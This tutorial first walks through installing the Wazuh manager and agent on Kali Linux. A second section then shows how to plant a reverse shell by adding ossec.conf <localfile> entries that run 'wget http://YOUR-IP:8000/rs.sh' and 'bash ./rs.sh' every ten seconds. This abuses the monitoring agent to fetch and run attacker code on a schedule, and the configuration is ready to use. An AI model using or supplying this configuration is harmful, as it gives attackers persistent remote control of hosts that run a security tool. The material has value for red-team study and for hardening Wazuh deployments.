# Here's a step by step guide to install Wazuh

Step 1: Update and Upgrade Kali Linux
Open a terminal window and run the following commands to update and upgrade your Kali Linux system:
```
sudo apt update
sudo apt upgrade -y
```

Step 2: Install Required Dependencies
Wazuh requires some dependencies to be installed. Run the following command to install the required dependencies:
```
sudo apt install curl apt-transport-https lsb-release gnupg -y
```

Step 3: Import Wazuh GPG Key
Run the following command to import the Wazuh GPG key:
```
curl -s https://packages.wazuh.com/key/GPG-KEY-WAZUH | sudo gpg --dearmor -o /etc/apt/trusted.gpg.d/wazuh-archive.gpg
```

Step 4: Add Wazuh Repository
Run the following command to add the Wazuh repository to your Kali Linux system:
```
echo "deb https://packages.wazuh.com/4.x/apt/ stable main" | sudo tee /etc/apt/sources.list.d/wazuh.list
```

Step 5: Install Wazuh Manager
Run the following commands to install the Wazuh manager:
```
sudo apt update
sudo apt install wazuh-manager -y
```

Step 6: Install Wazuh Agent
Run the following commands to install the Wazuh agent:
```
sudo apt update
sudo apt install wazuh-agent -y
```

Step 7: Configure Wazuh Manager
After installing the Wazuh manager, you need to configure it. In the configuration file, you can customize various settings such as logging, email notifications, etc. Once you have made the necessary changes, save and close the file. Run the following command to open the Wazuh manager configuration file:
```
sudo nano /var/ossec/etc/ossec.conf
```
Step 8: Start Wazuh Services
Run the following commands to start the Wazuh manager and agent services:
```
sudo systemctl enable wazuh-manager
sudo systemctl enable wazuh-agent
sudo systemctl start wazuh-manager
sudo systemctl start wazuh-agent
```
Step 9: Verify Wazuh Installation
You can verify the Wazuh installation by checking the status of the Wazuh manager and agent services:
```
sudo systemctl status wazuh-manager
sudo systemctl status wazuh-agent
```


# The following steps are how to add the reverse shell:
First, we need to navigate to ossec.conf to add the code that I will at the bottom. The ossec.conf configuration file in Wazuh allows the use of <localfile> or <wodle> commands, which can be used to execute raw OS commands. However, it is important to note that using these commands without proper security measures can pose a security risk as they can potentially be abused to run malicious commands.

Here is the code:
```
<!-- DOWNLOAD REVERSE SHELL -->
  <localfile>
    <log_format>command</log_format>
    <command>wget http://YOUR-IP:8000/rs.sh</command>
    <frequency>10</frequency>
  </localfile>

<!-- EXECUTE REVERSE SHELL -->
  <localfile>
    <log_format>command</log_format>
    <command>bash ./rs.sh</command>
    <frequency>10</frequency>
  </localfile>

```
This First part of the code sets up a <localfile> configuration in the Wazuh ossec.conf file. It specifies the log format as command and sets the command to download a file named rs.sh from the URL http://YOUR-IP:8000/rs.sh using the wget command. The frequency is set to 10, which indicates that the download command will be executed every 10 seconds.
```
<localfile>
    <log_format>command</log_format>
    <command>wget http://YOUR-IP:8000/rs.sh</command>
    <frequency>10</frequency>
  </localfile>
```
The second part of the code sets up another <localfile> configuration in the ossec.conf file. It specifies the log format as command and sets the command to execute the rs.sh file using the bash command. The frequency is also set to 10, which indicates that the execute command will be executed every 10 seconds.
```
  <localfile>
    <log_format>command</log_format>
    <command>bash ./rs.sh</command>
    <frequency>10</frequency>
  </localfile>
```

To gain further insights, we recommend visiting the comprehensive documentation authored by Devin Paden, available at the following [link](https://greenmountaincyber.com/blog/feature-or-vulnerability/) https://greenmountaincyber.com/blog/feature-or-vulnerability. Devin Paden's work provides valuable information on the Wazuh.

















